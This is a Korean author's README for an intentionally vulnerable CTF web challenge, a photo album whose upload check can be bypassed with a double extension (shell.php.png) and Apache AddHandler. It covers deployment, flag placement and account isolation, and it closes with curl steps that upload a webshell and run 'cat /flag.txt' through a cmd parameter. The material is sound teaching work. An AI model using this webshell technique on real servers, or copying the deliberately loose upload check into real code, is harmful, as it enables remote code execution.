# 🎄 X-mas Album — 출제자용 README

고등학생 대상 CTF용 **의도적으로 취약한** 파일 업로드 웹 챌린지입니다.
통제된 CTF 환경에 배포하는 **교육용 취약 타겟**입니다.

- **카테고리**: Web
- **난이도**: Easy
- **취약점**: 파일 업로드 (느슨한 화이트리스트 + 더블 익스텐션 → `AddHandler` 로 PHP 실행)
- **인증**: 회원가입/로그인(PHP 세션) + 계정별 랜덤 앨범 폴더 분리

> ⚠️ 이 애플리케이션은 **일부러 취약하게** 만들어졌습니다. 반드시 격리된 CTF 환경에서만 실행하세요.
> **의도된 취약점은 파일 업로드 하나뿐**이며, 인증/계정 기능은 정상적으로(안전하게) 구현되어 있습니다.

---

## 🆕 공유 인스턴스용 계정 분리 (변경사항)

CTFd 공유 인스턴스에서 모든 접속자가 같은 앨범을 공유하던 문제를 해결하기 위해
**회원가입/로그인 + 계정별 앨범 분리**를 추가했습니다.

- **회원가입/로그인/로그아웃**: PHP 세션 기반. `index/upload/gallery` 는 로그인 필수(비로그인 시 로그인 페이지로 리다이렉트).
- **계정별 랜덤 폴더**: 가입 시 `random_bytes(24)` → **48자 hex 토큰**을 발급해 계정에 저장하고,
  업로드는 `uploads/<토큰>/` 아래에 저장. 순차 ID·아이디 기반 등 추측 가능한 경로는 쓰지 않음.
- **갤러리 격리**: 본인 토큰 폴더만 스캔 → 남의 앨범은 목록에 안 뜸.
- **열거 차단**: `Options -Indexes` 로 `uploads/` 및 하위 폴더 디렉토리 리스팅 비활성화(요청 시 403).
- **직접 서빙 유지**: 업로드 파일은 PHP 중계 없이 **직접 URL 접근**으로 서빙 → `shell.php.png` 가 실제로 실행됨.
  "본인 외 접근 차단"은 소유권 검사가 아니라 **경로 추측 불가 + 리스팅 차단**으로 달성(의도된 업로드 취약점 보존).
- **계정 저장**: 웹 루트 바깥 `/var/www/data/users.db` (SQLite, PDO prepared statement).
  **에페메럴** — 컨테이너 재생성 시 초기화됨. (`pdo_sqlite` 확장은 Dockerfile 에서 설치)
- **인증 보안**: prepared statement(SQLi 불가), `password_hash()`/`password_verify()`(평문 저장 금지),
  로그인 시 `session_regenerate_id(true)`(세션 고정 방지).

---

## 🚀 빌드 & 실행

사전 요구사항: Docker + Docker Compose

```bash
cd album
docker compose up -d --build
```

- 접속: <http://localhost:8003>
- 포트 변경: `docker-compose.yml` 의 `ports` (`"8003:80"`) 에서 호스트 포트를 바꾸세요.

종료 / 정리:

```bash
docker compose down
```

---

## 🚩 플래그 변경

플래그는 컨테이너 시작 시 `entrypoint.sh` 가 `FLAG` 환경변수를 읽어
웹 루트 바깥인 `/flag.txt` 에 기록합니다. 웹에서는 직접 접근할 수 없고,
**웹쉘 RCE 로 명령을 실행해야만** 읽을 수 있습니다.

`docker-compose.yml` 에서 값을 바꾸면 됩니다:

```yaml
    environment:
      FLAG: "xmas{여기에_원하는_플래그}"
```

변경 후 다시 띄우기:

```bash
docker compose up -d --force-recreate
```

형식: `xmas{...}`

---

## 🧩 동작 개요

| 경로 | 설명 |
|------|------|
| `/register.php` | 회원가입 (랜덤 앨범 토큰 발급 + 자동 로그인) |
| `/login.php`    | 로그인 (세션 발급) |
| `/logout.php`   | 로그아웃 (세션 파기) |
| `/index.php`    | 메인 + 업로드 폼 (★로그인 필요, 본인 앨범 경로 노출) |
| `/upload.php`   | 업로드 처리 (★로그인 필요, ★느슨한 확장자 검증) |
| `/gallery.php`  | 본인 폴더 썸네일 + 실제 경로 노출 (★로그인 필요) |
| `/auth.php`     | 공용 인증/DB 헬퍼 (직접 접근용 아님) |
| `/uploads/<토큰>/` | 계정별 업로드 저장소 (웹 접근 + PHP 실행 가능, 리스팅 차단) |
| `/flag.txt`     | 플래그 (웹 루트 바깥, RCE 로만 획득) |

---

## 🔧 취약점 설계 요약 (상세는 `solution.md`)

1. `upload.php` 가 `pathinfo(PATHINFO_EXTENSION)` 으로 **마지막 확장자만** 검사 → `shell.php.png` 통과.
2. `apache/xmas-album.conf` 의 `AddHandler application/x-httpd-php .php` 가
   파일명 **어디에든** `.php` 가 있으면 PHP 로 실행 → `shell.php.png` 실행됨.
3. 업로드 디렉토리가 웹 접근 + PHP 실행 가능 → 웹쉘 트리거.

소스 유출 방지(`.git`, `*.bak`, `*~`, `*.swp` 차단)는 적용했지만,
**의도된 취약점은 그대로 동작**합니다.

---

## ✅ 동작 검증 (요약)

로그인 세션이 필요하므로 쿠키 저장(`-c/-b`)을 사용합니다.

```bash
J=cookies.txt

# 0) 회원가입(자동 로그인) — 응답에서 본인 앨범 경로 uploads/<토큰>/ 확인
curl -s -c $J -b $J -L \
  --data-urlencode 'username=alice' \
  --data-urlencode 'password=alicepw123' \
  --data-urlencode 'confirm=alicepw123' \
  http://localhost:8003/register.php | grep -oE 'uploads/[0-9a-f]{48}'

TOKEN=<위에서_확인한_토큰>

# 1) 웹쉘 업로드 (본인 폴더에 저장됨)
curl -s -c $J -b $J -F 'photo=@shell.php.png' http://localhost:8003/upload.php

# 2) RCE 로 플래그 읽기 (경로를 아는 본인은 직접 접근해 실행)
curl -s "http://localhost:8003/uploads/$TOKEN/shell.php.png?cmd=cat%20/flag.txt"
# -> xmas{...}
```

> 분리 검증: 다른 계정 B 로 로그인해도 A 가 올린 파일이 갤러리에 보이지 않고,
> `GET /uploads/` 및 `GET /uploads/<A의_토큰>/` 는 리스팅이 꺼져 있어 403 을 반환합니다.

자세한 단계별 익스플로잇은 `solution.md` 참고.
